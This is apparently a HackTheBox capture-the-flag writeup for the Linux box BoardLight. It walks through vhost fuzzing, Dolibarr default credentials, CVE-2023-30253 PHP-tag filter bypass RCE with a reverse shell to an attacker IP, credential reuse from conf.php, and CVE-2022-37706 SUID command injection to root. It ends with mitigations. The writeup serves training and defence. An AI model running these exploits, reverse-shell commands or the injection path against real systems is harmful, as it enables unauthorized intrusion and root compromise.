# BoardLight: HackTheBox Writeup

**Difficulty:** Easy
**OS:** Linux
**IP:** 10.129.x.x

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Virtual Host Discovery](#2-virtual-host-discovery)
3. [Dolibarr RCE (CVE-2023-30253)](#3-dolibarr-rce-cve-2023-30253)
4. [Credential Reuse: SSH as larissa](#4-credential-reuse-ssh-as-larissa)
5. [Privilege Escalation: enlightenment_sys (CVE-2022-37706)](#5-privilege-escalation-enlightenment_sys-cve-2022-37706)

   ---

   ## 1. Reconnaissance

   ### TCP Scan

   ```bash
   nmap -T4 -sV -sC -n -Pn 10.129.x.x
   ```

   **Results:**
   - Port 22: OpenSSH 8.2p1
   - Port 80: Apache 2.4.41
  
     Two ports, and one of them is SSH with no obvious way in yet. The web server on port 80 is the entire attack surface.

     ### Web Enumeration

     Browsing to port 80 showed a static site with no forms, no login, nothing that looked exploitable. Directory fuzzing against the root site turned up nothing useful either:

     ```bash
     ffuf -w /usr/share/wordlists/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt -u http://board.htb/FUZZ
     ```

     Zero results worth chasing. On a box where the visible site is a dead end, the next move is to check whether there's a second application hiding behind a different hostname on the same IP.

     ---

     ## 2. Virtual Host Discovery

     ```bash
     ffuf -w /usr/share/wordlists/SecLists/Discovery/DNS/combined_subdomains.txt -u http://board.htb -H "Host: FUZZ.board.htb"
     ```

     This fuzzes the `Host` header rather than the URL path. Apache (and most web servers) can serve a completely different application depending on what hostname the request claims to be for, even though every request is hitting the same IP and port. The static site on `board.htb` and whatever's hiding behind a vhost are, from the network's point of view, indistinguishable until you ask for the right name.

     **Result:** `crm.board.htb` responded differently from the baseline (filtered by response size), confirming it was live.

     ```bash
     echo "10.129.231.37 crm.board.htb" | sudo tee -a /etc/hosts
     ```

     > **Why this matters beyond this box:** the static site gave nothing away. Every real finding on this machine came from a hostname that was never linked anywhere. Vhost fuzzing isn't an optional extra step on a CTF box, it's often the actual attack surface.

   ---

   ## 3. Dolibarr RCE (CVE-2023-30253)

   ### Identifying the Application

   `crm.board.htb` served a login page for **Dolibarr 17.0.0**, an open-source ERP/CRM suite. The version number was printed directly on the login page footer.

   ### Getting In

   ```
   admin : admin
   ```

   Dolibarr ships without forced credential rotation on first install, and `admin:admin` is the most commonly left default. It worked, though the account landed with several modules disabled, not full administrative reach.

   ### The Vulnerability

   Dolibarr 17.0.0, with the CMS Website module enabled, filters user-supplied content for the PHP opening tag `<?php` before rendering it, specifically to stop authenticated users from injecting executable code into website page content. The filter is a literal, case-sensitive string match against `<?php`.

   PHP itself does not care about the case of its opening tag. `<?PHP` is executed exactly the same as `<?php`. The filter only ever checks for the lowercase form, so uppercasing the tag walks straight past the check while still being executed by the PHP interpreter underneath. That's the entire vulnerability: a security control that filters the string, not the language.

   ### Exploitation

   Used the public exploit for this CVE, which creates a CMS website page containing an uppercase-tagged PHP payload and requests it to trigger execution:

   ```bash
   python3 exploit.py http://crm.board.htb admin admin 10.10.14.43 4444
   ```

   Listener:

   ```bash
   nc -lvnp 4444
   ```

   **Result:** reverse shell as `www-data`.

   ---

   ## 4. Credential Reuse: SSH as larissa

   ### Finding the Application Config

   ```bash
   cd /var/www/html/crm.board.htb/htdocs/conf
   cat conf.php
   ```

   Dolibarr's configuration file, like most PHP application configs, stores its database credentials in plaintext so the application can authenticate to MySQL on every request:

   ```
   Database User: dolibarrowner
   Password: serverfun2$2023!!
   ```

   That specific password is unusual enough that it's worth trying against any real system accounts found on the box, rather than just the database.

   ### Finding a User to Target

   ```bash
   cat /etc/passwd
   ```

   One non-service account stood out: `larissa`.

   ### Credential Reuse

   ```bash
   ssh larissa@boardlight.htb
   ```

   The Dolibarr database password worked for larissa's SSH login too. This is password reuse between an application config and a real system account, a genuinely common finding on real engagements, not just a CTF pattern: whoever set up the box account and whoever configured the database used the same password.

   ```bash
   cat /home/larissa/user.txt
   ```

   ---

   ## 5. Privilege Escalation: enlightenment_sys (CVE-2022-37706)

   ### Enumeration

   ```bash
   sudo -l
   ```

   No usable sudo rights. Moved to SUID binaries:

   ```bash
   find / -perm -4000 -type f 2>/dev/null
   ```

   Among the standard system SUID binaries, one stood out as unusual:

   ```
   /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys
   ```

   This isn't a standard Linux utility. It belongs to the Enlightenment desktop window manager, and it's installed with the SUID bit set, meaning it runs as root regardless of who invokes it.

   ```bash
   searchsploit enlightenment
   ```

   Confirmed a known privilege escalation vulnerability: **CVE-2022-37706**, exploit-db ID 51180.

   ### Understanding the Vulnerability

   `enlightenment_sys` is a setuid-root helper that Enlightenment uses to run privileged operations, mount requests among them, on behalf of a normal user. To stop that being an open door to root, it checks that any device path it's asked to mount actually starts with `/dev/`.

   The check is a plain `strncmp` against the literal string `/dev/`. A path like `/dev/../tmp/;/tmp/exploit` starts with `/dev/` character-for-character, so it passes the check, even though `/dev/../tmp/` actually resolves to `/tmp/`. The validation looks at the start of the string, not where the path actually points.

   That path also contains a semicolon. The binary builds its final `mount` shell command by concatenating pieces together with `eina_strbuf_append_printf()`, and in that process the double quotes that would have kept the path treated as one literal argument get stripped out. What's left is a raw semicolon sitting inside a string that gets handed to `system()`. In a shell, `;` ends one command and starts the next. The mount command executes, and whatever comes after the semicolon executes immediately afterward, as root, because the whole process is running with root privileges thanks to the SUID bit.

   In short: a path-prefix check that doesn't resolve `..`, combined with a command string built by concatenation instead of proper argument passing, adds up to root-level command injection from an unprivileged shell.

   This is the same underlying bug class as the PATH hijacks in the Pandora and Usage writeups in this repo: a privileged process trusts input it should have validated more strictly. Different surface, same root cause.

   ### Exploitation

   Ran the public exploit-db PoC for CVE-2022-37706:

   ```bash
   searchsploit -m 51180
   python3 51180.py
   ```

   The script automates exactly the steps above: it stages a payload file at a path under `/tmp` prefixed to look like it starts with `/dev/`, and lets `enlightenment_sys` build and execute the poisoned mount command.

   ```bash
   whoami
   # root
   cat /root/root.txt
   ```

   ---

   ## Attack Chain Summary

   ```
   nmap: port 80 only, static site
   ↓
   vhost fuzz: crm.board.htb discovered
   ↓
   Dolibarr 17.0.0 login: admin:admin default creds
   ↓
   CVE-2023-30253: case filter bypass (<?PHP vs <?php), PHP injection
   ↓
   reverse shell as www-data
   ↓
   conf.php: dolibarrowner DB password
   ↓
   password reuse: ssh larissa@boardlight.htb
   ↓
   find SUID: enlightenment_sys (CVE-2022-37706)
   ↓
   /dev/../ prefix bypass + unsanitized semicolon in mount command
   ↓
   root
   ```

   ## Lessons Learned

   | Finding | Impact | Mitigation |
   |---|---|---|
   | Real application hidden behind an unlinked vhost | Entire attack surface invisible to path-based fuzzing alone | Don't stop at directory fuzzing; always fuzz vhosts on multi-app hosts |
   | Dolibarr default admin:admin credentials | Full CMS access with zero effort | Force credential rotation on first login for any admin panel |
   | Case-sensitive PHP tag filter (CVE-2023-30253) | Filter bypass leading to authenticated RCE | Validate against the language's actual parsing rules, not one literal string |
   | Database password reused as a system account password | One leaked config credential becomes a full user shell | Never reuse app-service credentials for real user or system accounts |
   | SUID binary validates a path prefix without resolving `..` | Root-level command injection via path traversal | Resolve paths to their canonical form before validating them, and build shell commands with proper argument arrays, never string concatenation |

   ## Key Concepts

   **Vhost fuzzing is not optional on multi-app hosts.** A default Apache/nginx vhost config can serve a completely different site depending on the `Host` header. Path-based directory fuzzing against the wrong vhost tells you nothing about what else is running on the same IP.

   **Prefix checks are not path resolution.** `strncmp(path, "/dev/", 5)` confirms a string starts with five specific characters. It does not confirm where the path resolves to once `..` segments are processed. Any validation that matters for security should check the canonicalized path, not the raw string.

   **String concatenation into a shell command is command injection waiting to happen.** `enlightenment_sys` tried to defend against this by stripping some characters, but the moment it strips the quotes that would have kept a value as one argument, any shell metacharacter inside that value becomes live. Building commands as argument arrays (never invoking a shell at all) avoids the entire class of bug.

   ## Tools Used

   - `nmap`: port and service enumeration
   - `ffuf`: vhost fuzzing
   - `searchsploit`: local exploit database lookup
   - `netcat`: reverse shell listener
   - CVE-2023-30253 public exploit: Dolibarr authenticated RCE
   - CVE-2022-37706 public exploit (exploit-db 51180): enlightenment_sys privilege escalation
     
